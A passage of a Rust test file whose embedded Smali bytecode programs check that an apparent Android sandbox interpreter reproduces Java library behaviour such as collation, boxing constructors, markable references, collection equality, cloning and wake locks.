    invoke-direct {v1, v2, v3}, Ljava/util/Locale;-><init>(Ljava/lang/String;Ljava/lang/String;)V
    invoke-static {v1}, Ljava/text/Collator;->getInstance(Ljava/util/Locale;)Ljava/text/Collator;
    move-result-object v1
    # Lower case first, but only where the letters are equal.
    invoke-static {v0, v1, v2, v3}, Ltest/Sort;->add(Ljava/lang/StringBuilder;Ljava/text/Collator;Ljava/lang/String;Ljava/lang/String;)V
    const-string v4, "Pk 1"
    invoke-static {v0, v1, v2, v4}, Ltest/Sort;->add(Ljava/lang/StringBuilder;Ljava/text/Collator;Ljava/lang/String;Ljava/lang/String;)V
    const/4 v4, 0x1
    invoke-virtual {v1, v4}, Ljava/text/Collator;->setStrength(I)V
    invoke-static {v0, v1, v2, v3}, Ltest/Sort;->add(Ljava/lang/StringBuilder;Ljava/text/Collator;Ljava/lang/String;Ljava/lang/String;)V
    invoke-static {v0, v1, p0, v3}, Ltest/Sort;->add(Ljava/lang/StringBuilder;Ljava/text/Collator;Ljava/lang/String;Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn collator_orders_ascii_and_refuses_the_rest() {
    with_smali(&[("Sort.smali", COLLATOR_SMALI)], |p| {
        let lift = lift_fn(p);
        let desc = "(Ljava/lang/String;)Ljava/lang/String;";
        let run = find_method(p, "Ltest/Sort;", "run", desc);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = sess.call(&base_req(run, vec![WireValue::string("p")]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), "-110-1");
        let rep = sess.call(&base_req(run, vec![WireValue::string("ł")]));
        assert_eq!(rep.response.status, EvalStatus::Refused, "{rep:?}");
    })
    .expect("smali test ran");
}

const NEW_BOX_SMALI: &str = r#".class public Ltest/NewBox;
.super Ljava/lang/Object;

.field static final RATE:Ljava/lang/Double;

.method static constructor <clinit>()V
    .registers 2
    new-instance v0, Ljava/lang/Double;
    const-string v1, "2.5"
    invoke-direct {v0, v1}, Ljava/lang/Double;-><init>(Ljava/lang/String;)V
    sput-object v0, Ltest/NewBox;->RATE:Ljava/lang/Double;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    sget-object v1, Ltest/NewBox;->RATE:Ljava/lang/Double;
    invoke-virtual {v1}, Ljava/lang/Double;->doubleValue()D
    move-result-wide v2
    const-wide/high16 v4, 0x4010000000000000L    # 4.0
    mul-double/2addr v2, v4
    double-to-int v2, v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    new-instance v1, Ljava/lang/Float;
    invoke-direct {v1, v4, v5}, Ljava/lang/Float;-><init>(D)V
    invoke-virtual {v1}, Ljava/lang/Number;->intValue()I
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    new-instance v1, Ljava/lang/Integer;
    const-string v2, "-7"
    invoke-direct {v1, v2}, Ljava/lang/Integer;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    new-instance v1, Ljava/lang/Character;
    const/16 v2, 0x63
    invoke-direct {v1, v2}, Ljava/lang/Character;-><init>(C)V
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    new-instance v1, Ljava/lang/Boolean;
    const/4 v2, 0x0
    invoke-direct {v1, v2}, Ljava/lang/Boolean;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    :try_double
    new-instance v1, Ljava/lang/Double;
    const-string v3, "x"
    invoke-direct {v1, v3}, Ljava/lang/Double;-><init>(Ljava/lang/String;)V
    :end_double
    .catch Ljava/lang/NumberFormatException; {:try_double .. :end_double} :null_long
    goto :end
    :null_long
    move-exception v1
    :try_long
    new-instance v1, Ljava/lang/Long;
    invoke-direct {v1, v2}, Ljava/lang/Long;-><init>(Ljava/lang/String;)V
    :end_long
    .catch Ljava/lang/NumberFormatException; {:try_long .. :end_long} :caught
    goto :end
    :caught
    move-exception v1
    const-string v1, "!"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :end
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn boxes_have_their_old_constructors() {
    assert_eq!(run_text("Ltest/NewBox;", NEW_BOX_SMALI), "104-7cfalse!");
}

const MARKABLE_SMALI: &str = r#".class public Ltest/Markable;
.super Ljava/lang/Object;

.method private static add(Ljava/lang/StringBuilder;Ljava/util/concurrent/atomic/AtomicMarkableReference;Z)V
    .registers 5
    invoke-virtual {p0, p2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    const/4 v0, 0x1
    new-array v0, v0, [Z
    invoke-virtual {p1, v0}, Ljava/util/concurrent/atomic/AtomicMarkableReference;->get([Z)Ljava/lang/Object;
    move-result-object v1
    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const/4 v1, 0x0
    aget-boolean v0, v0, v1
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const/4 v4, 0x0
    const/4 v5, 0x1
    const-string v2, "a"
    const-string v3, "b"
    new-instance v1, Ljava/util/concurrent/atomic/AtomicMarkableReference;
    invoke-direct {v1, v2, v4}, Ljava/util/concurrent/atomic/AtomicMarkableReference;-><init>(Ljava/lang/Object;Z)V
    invoke-virtual {v1}, Ljava/util/concurrent/atomic/AtomicMarkableReference;->isMarked()Z
    move-result v6
    invoke-static {v0, v1, v6}, Ltest/Markable;->add(Ljava/lang/StringBuilder;Ljava/util/concurrent/atomic/AtomicMarkableReference;Z)V
    # The mark does not match.
    invoke-virtual/range {v1 .. v5}, Ljava/util/concurrent/atomic/AtomicMarkableReference;->compareAndSet(Ljava/lang/Object;Ljava/lang/Object;ZZ)Z
    move-result v6
    invoke-static {v0, v1, v6}, Ltest/Markable;->add(Ljava/lang/StringBuilder;Ljava/util/concurrent/atomic/AtomicMarkableReference;Z)V
    invoke-virtual/range {v1 .. v5}, Ljava/util/concurrent/atomic/AtomicMarkableReference;->compareAndSet(Ljava/lang/Object;Ljava/lang/Object;ZZ)Z
    move-result v6
    invoke-static {v0, v1, v6}, Ltest/Markable;->add(Ljava/lang/StringBuilder;Ljava/util/concurrent/atomic/AtomicMarkableReference;Z)V
    invoke-virtual {v1, v3, v4}, Ljava/util/concurrent/atomic/AtomicMarkableReference;->attemptMark(Ljava/lang/Object;Z)Z
    move-result v6
    invoke-static {v0, v1, v6}, Ltest/Markable;->add(Ljava/lang/StringBuilder;Ljava/util/concurrent/atomic/AtomicMarkableReference;Z)V
    const/4 v2, 0x0
    invoke-virtual {v1, v2, v5}, Ljava/util/concurrent/atomic/AtomicMarkableReference;->set(Ljava/lang/Object;Z)V
    invoke-virtual {v1}, Ljava/util/concurrent/atomic/AtomicMarkableReference;->getReference()Ljava/lang/Object;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_markable_reference_swaps_value_and_mark_together() {
    assert_eq!(
        run_text("Ltest/Markable;", MARKABLE_SMALI),
        "falsea0trueb1falseb1trueb0null"
    );
}

const OWN_EQUALS_SMALI: &str = r#".class public Ltest/OwnSet;
.super Ljava/lang/Object;
.implements Ljava/util/Set;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public iterator()Ljava/util/Iterator;
    .registers 2
    const-string v0, "x"
    invoke-static {v0}, Ljava/util/Collections;->singletonList(Ljava/lang/Object;)Ljava/util/List;
    move-result-object v0
    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;
    move-result-object v0
    return-object v0
.end method

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    .registers 4
    invoke-virtual {p1, p2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Ltest/Own;
    invoke-direct {v1}, Ltest/Own;-><init>()V
    new-instance v2, Ltest/OwnSet;
    invoke-direct {v2}, Ltest/OwnSet;-><init>()V
    const-string v5, "x"
    new-instance v3, Ljava/util/ArrayList;
    invoke-direct {v3}, Ljava/util/ArrayList;-><init>()V
    new-instance v4, Ljava/util/HashSet;
    invoke-direct {v4}, Ljava/util/HashSet;-><init>()V
    invoke-static {v0, v3, v1}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v3, v5}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z
    invoke-virtual {v4, v5}, Ljava/util/HashSet;->add(Ljava/lang/Object;)Z
    invoke-static {v0, v3, v1}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v1, v3}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v3, v2}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v4, v2}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v4, v1}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v3, v5}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v1}, Ljava/util/Collections;->unmodifiableList(Ljava/util/List;)Ljava/util/List;
    move-result-object v1
    invoke-static {v0, v3, v1}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    const-string v5, "y"
    const/4 v1, 0x0
    invoke-virtual {v3, v1, v5}, Ljava/util/ArrayList;->set(ILjava/lang/Object;)Ljava/lang/Object;
    new-instance v1, Ltest/Own;
    invoke-direct {v1}, Ltest/Own;-><init>()V
    invoke-static {v0, v3, v1}, Ltest/OwnSet;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// A framework list or set was never equal to an app's own.
#[test]
fn framework_collections_equal_an_apps_own() {
    let sources = [
        ("Own.smali", OWN_LIST_SMALI),
        ("OwnSet.smali", OWN_EQUALS_SMALI),
    ];
    with_smali(&sources, |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/OwnSet;", "run", "()Ljava/lang/String;");
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = sess.call(&base_req(run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), "011010010");
    })
    .expect("smali test ran");
}

const APPEND_SMALI: &str = r#".class public Ltest/Append;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 3
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Ljava/math/BigDecimal;
    const-string v2, "1.50"
    invoke-direct {v1, v2}, Ljava/math/BigDecimal;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v2, "|"
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-class v1, Ltest/Append;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-class v1, Ljava/util/List;
    invoke-static {v1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-class v1, [Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    sget-object v1, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn classes_and_helper_numbers_append_as_text() {
    with_smali(&[("Append.smali", APPEND_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/Append;", "run", "()Ljava/lang/String;");
        let mut req = base_req(run, vec![]);
        req.use_jdk_helper = true;
        let resp = eval_sandbox(p, &lift, Some(&FakeJdkSession::new()), None, &req);
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(
            wire_text(resp.value.as_ref().unwrap()),
            "1.50|class test.Append|interface java.util.List|class [Ljava.lang.String;|int"
        );
    })
    .expect("smali test ran");
}

const HELPER_CLASS_SMALI: &str = r".class public Ltest/HelperClass;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 3
    const-wide/16 v0, 0x1
    invoke-static {v0, v1}, Ljava/math/BigDecimal;->valueOf(J)Ljava/math/BigDecimal;
    move-result-object v0
    # R8's null check.
    invoke-virtual {v0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    # A constant is one object.
    sget-object v0, Ljava/math/BigDecimal;->ZERO:Ljava/math/BigDecimal;
    sget-object v1, Ljava/math/BigDecimal;->ZERO:Ljava/math/BigDecimal;
    if-ne v0, v1, :other
    invoke-virtual {v0}, Ljava/math/BigDecimal;->getClass()Ljava/lang/Class;
    move-result-object v0
    const-class v1, Ljava/math/BigDecimal;
    if-ne v0, v1, :other
    invoke-virtual {v0}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :other
    const/4 v0, 0x0
    return-object v0
.end method
";

#[test]
fn a_helper_object_knows_its_class() {
    with_smali(&[("HelperClass.smali", HELPER_CLASS_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/HelperClass;", "run", "()Ljava/lang/String;");
        let mut req = base_req(run, vec![]);
        req.use_jdk_helper = true;
        let resp = eval_sandbox(p, &lift, Some(&FakeJdkSession::new()), None, &req);
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(
            wire_text(resp.value.as_ref().unwrap()),
            "java.math.BigDecimal"
        );
    })
    .expect("smali test ran");
}

const CLONE_BASE_SMALI: &str = r".class public Ltest/CloneBase;
.super Ljava/lang/Object;

.field private a:I
.field public arr:[I

.method public constructor <init>()V
    .registers 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    const/4 v0, 0x5
    iput v0, p0, Ltest/CloneBase;->a:I
    const/4 v1, 0x1
    new-array v1, v1, [I
    iput-object v1, p0, Ltest/CloneBase;->arr:[I
    return-void
.end method

.method public setA(I)V
    .registers 2
    iput p1, p0, Ltest/CloneBase;->a:I
    return-void
.end method

.method public getA()I
    .registers 2
    iget v0, p0, Ltest/CloneBase;->a:I
    return v0
.end method

.method public copy()Ljava/lang/Object;
    .registers 2
    invoke-super {p0}, Ljava/lang/Object;->clone()Ljava/lang/Object;
    move-result-object v0
    return-object v0
.end method
";

const CLONE_MAP_SMALI: &str = r".class public Ltest/CloneMap;
.super Ljava/util/HashMap;

.field public tag:I

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/util/HashMap;-><init>()V
    return-void
.end method
";

const CLONE_SMALI: &str = r#".class public Ltest/Clone;
.super Ltest/CloneBase;
.implements Ljava/lang/Cloneable;

.field public b:J

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ltest/CloneBase;-><init>()V
    return-void
.end method

.method private static add(Ljava/lang/StringBuilder;I)V
    .registers 3
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v0, ","
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 9
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Ltest/Clone;
    invoke-direct {v1}, Ltest/Clone;-><init>()V
    const-wide/16 v4, 0x7
    iput-wide v4, v1, Ltest/Clone;->b:J
    invoke-virtual {v1}, Ltest/Clone;->copy()Ljava/lang/Object;
    move-result-object v2
    check-cast v2, Ltest/Clone;
    # The copy has its own fields and shares what they refer to.
    const/16 v3, 0x9
    invoke-virtual {v1, v3}, Ltest/Clone;->setA(I)V
    iget-object v6, v1, Ltest/CloneBase;->arr:[I
    const/4 v7, 0x0
    aput v3, v6, v7
    invoke-virtual {v2}, Ltest/Clone;->getA()I
    move-result v3
    invoke-static {v0, v3}, Ltest/Clone;->add(Ljava/lang/StringBuilder;I)V
    iget-wide v4, v2, Ltest/Clone;->b:J
    long-to-int v3, v4
    invoke-static {v0, v3}, Ltest/Clone;->add(Ljava/lang/StringBuilder;I)V
    iget-object v6, v2, Ltest/CloneBase;->arr:[I
    aget v3, v6, v7
    invoke-static {v0, v3}, Ltest/Clone;->add(Ljava/lang/StringBuilder;I)V
    invoke-virtual {v1, v2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v3
    invoke-static {v0, v3}, Ltest/Clone;->add(Ljava/lang/StringBuilder;I)V
    # A subclass of a framework class keeps its class and fields.
    new-instance v1, Ltest/CloneMap;
    invoke-direct {v1}, Ltest/CloneMap;-><init>()V
    const/4 v3, 0x3
    iput v3, v1, Ltest/CloneMap;->tag:I
    const-string v6, "k"
    invoke-virtual {v1, v6, v6}, Ltest/CloneMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-virtual {v1}, Ltest/CloneMap;->clone()Ljava/lang/Object;
    move-result-object v2
    check-cast v2, Ltest/CloneMap;
    invoke-virtual {v1}, Ltest/CloneMap;->clear()V
    iget v3, v2, Ltest/CloneMap;->tag:I
    invoke-static {v0, v3}, Ltest/Clone;->add(Ljava/lang/StringBuilder;I)V
    invoke-virtual {v2}, Ltest/CloneMap;->size()I
    move-result v3
    invoke-static {v0, v3}, Ltest/Clone;->add(Ljava/lang/StringBuilder;I)V
    new-instance v1, Ltest/CloneBase;
    invoke-direct {v1}, Ltest/CloneBase;-><init>()V
    :try_start
    invoke-virtual {v1}, Ltest/CloneBase;->copy()Ljava/lang/Object;
    :try_end
    .catch Ljava/lang/CloneNotSupportedException; {:try_start .. :try_end} :caught
    goto :end
    :caught
    move-exception v1
    invoke-virtual {v1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :end
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// Runs `class.run()` of a program of several classes.
fn run_texts(class: &str, sources: &[(&str, &str)]) -> String {
    with_smali(sources, |p| {
        let lift = lift_fn(p);
        let run = find_method(p, class, "run", "()Ljava/lang/String;");
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = sess.call(&base_req(run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        wire_text(rep.response.value.as_ref().unwrap())
    })
    .expect("smali test ran")
}

#[test]
fn object_clone_copies_an_apps_own_cloneable() {
    let sources = [
        ("CloneBase.smali", CLONE_BASE_SMALI),
        ("CloneMap.smali", CLONE_MAP_SMALI),
        ("Clone.smali", CLONE_SMALI),
    ];
    assert_eq!(
        run_texts("Ltest/Clone;", &sources),
        "5,7,9,0,3,1,Class test.CloneBase doesn't implement Cloneable"
    );
}

/// A map of one entry, `x` to `value`, which is also that entry.
const OWN_MAP_SMALI: &str = r#".class public Ltest/OwnMap;
.super Ljava/lang/Object;
.implements Ljava/util/Map;
.implements Ljava/util/Map$Entry;

.field private final value:Ljava/lang/Object;

.method public constructor <init>(Ljava/lang/Object;)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/OwnMap;->value:Ljava/lang/Object;
    return-void
.end method

.method public size()I
    .registers 2
    const/4 v0, 0x1
    return v0
.end method

.method public getKey()Ljava/lang/Object;
    .registers 2
    const-string v0, "x"
    return-object v0
.end method

.method public getValue()Ljava/lang/Object;
    .registers 2
    iget-object v0, p0, Ltest/OwnMap;->value:Ljava/lang/Object;
    return-object v0
.end method

.method public containsKey(Ljava/lang/Object;)Z
    .registers 3
    const-string v0, "x"
    invoke-virtual {v0, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v0
    return v0
.end method

.method public get(Ljava/lang/Object;)Ljava/lang/Object;
    .registers 3
    # As a sorted map does with a key it cannot compare.
    check-cast p1, Ljava/lang/String;
    invoke-virtual {p0, p1}, Ltest/OwnMap;->containsKey(Ljava/lang/Object;)Z
    move-result v0
    if-nez v0, :found
    const/4 v0, 0x0
    return-object v0
    :found
    iget-object v0, p0, Ltest/OwnMap;->value:Ljava/lang/Object;
    return-object v0
.end method

.method public entrySet()Ljava/util/Set;
    .registers 2
    invoke-static {p0}, Ljava/util/Collections;->singleton(Ljava/lang/Object;)Ljava/util/Set;
    move-result-object v0
    return-object v0
.end method

.method public equals(Ljava/lang/Object;)Z
    .registers 3
    new-instance v0, Ljava/util/HashMap;
    invoke-direct {v0, p0}, Ljava/util/HashMap;-><init>(Ljava/util/Map;)V
    invoke-virtual {v0, p1}, Ljava/util/HashMap;->equals(Ljava/lang/Object;)Z
    move-result v0
    return v0
.end method

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    .registers 4
    invoke-virtual {p1, p2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v5, "x"
    const/4 v6, 0x0
    new-instance v1, Ltest/OwnMap;
    invoke-direct {v1, v5}, Ltest/OwnMap;-><init>(Ljava/lang/Object;)V
    new-instance v2, Ltest/OwnMap;
    invoke-direct {v2, v6}, Ltest/OwnMap;-><init>(Ljava/lang/Object;)V
    new-instance v3, Ljava/util/HashMap;
    invoke-direct {v3}, Ljava/util/HashMap;-><init>()V
    # Empty: 0
    invoke-static {v0, v3, v1}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v3, v5, v5}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    # {x=x} and its own map, both ways: 11
    invoke-static {v0, v3, v1}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v1, v3}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    # Another value, and no map: 00
    invoke-static {v0, v3, v2}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v3, v5}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    # An unmodifiable view, both ways, and against the own map: 111
    invoke-static {v3}, Ljava/util/Collections;->unmodifiableMap(Ljava/util/Map;)Ljava/util/Map;
    move-result-object v4
    invoke-static {v0, v3, v4}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v4, v3}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-static {v0, v4, v1}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    # The entry: 1
    invoke-virtual {v3}, Ljava/util/HashMap;->entrySet()Ljava/util/Set;
    move-result-object v4
    invoke-interface {v4}, Ljava/util/Set;->iterator()Ljava/util/Iterator;
    move-result-object v4
    invoke-interface {v4}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    move-result-object v4
    invoke-static {v0, v4, v1}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    # A null value is not a missing key: 1, then 0
    invoke-virtual {v3, v5, v6}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-static {v0, v3, v2}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v3}, Ljava/util/HashMap;->clear()V
    const-string v4, "y"
    invoke-virtual {v3, v4, v6}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-static {v0, v3, v2}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    # A key of a class the other map does not take: 0
    invoke-virtual {v3}, Ljava/util/HashMap;->clear()V
    invoke-virtual {v3, v0, v5}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-static {v0, v3, v1}, Ltest/OwnMap;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;Ljava/lang/Object;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// A framework map was never equal to an app's own or to an unmodifiable view.
#[test]
fn framework_maps_equal_an_apps_own() {
    assert_eq!(run_text("Ltest/OwnMap;", OWN_MAP_SMALI), "011001111100");
}

const PHONE_STATE_SMALI: &str = r#".class public Ltest/PhoneState;
.super Ljava/lang/Object;

.method private static add(Ljava/lang/StringBuilder;Landroid/os/PowerManager$WakeLock;)V
    .registers 3
    invoke-virtual {p1}, Landroid/os/PowerManager$WakeLock;->isHeld()Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run(Landroid/content/Context;)Ljava/lang/String;
    .registers 9
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "power"
    invoke-virtual {p0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/os/PowerManager;
    const/4 v2, 0x1
    const-string v3, "t"
    invoke-virtual {v1, v2, v3}, Landroid/os/PowerManager;->newWakeLock(ILjava/lang/String;)Landroid/os/PowerManager$WakeLock;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/PhoneState;->add(Ljava/lang/StringBuilder;Landroid/os/PowerManager$WakeLock;)V
    # Counted: two acquires need two releases.
    invoke-virtual {v2}, Landroid/os/PowerManager$WakeLock;->acquire()V
    invoke-virtual {v2}, Landroid/os/PowerManager$WakeLock;->acquire()V
    invoke-virtual {v2}, Landroid/os/PowerManager$WakeLock;->release()V
    invoke-static {v0, v2}, Ltest/PhoneState;->add(Ljava/lang/StringBuilder;Landroid/os/PowerManager$WakeLock;)V
    invoke-virtual {v2}, Landroid/os/PowerManager$WakeLock;->release()V
    invoke-static {v0, v2}, Ltest/PhoneState;->add(Ljava/lang/StringBuilder;Landroid/os/PowerManager$WakeLock;)V
    # A timeout releases it, after which release() is no error.
    const-wide/16 v4, 0x32
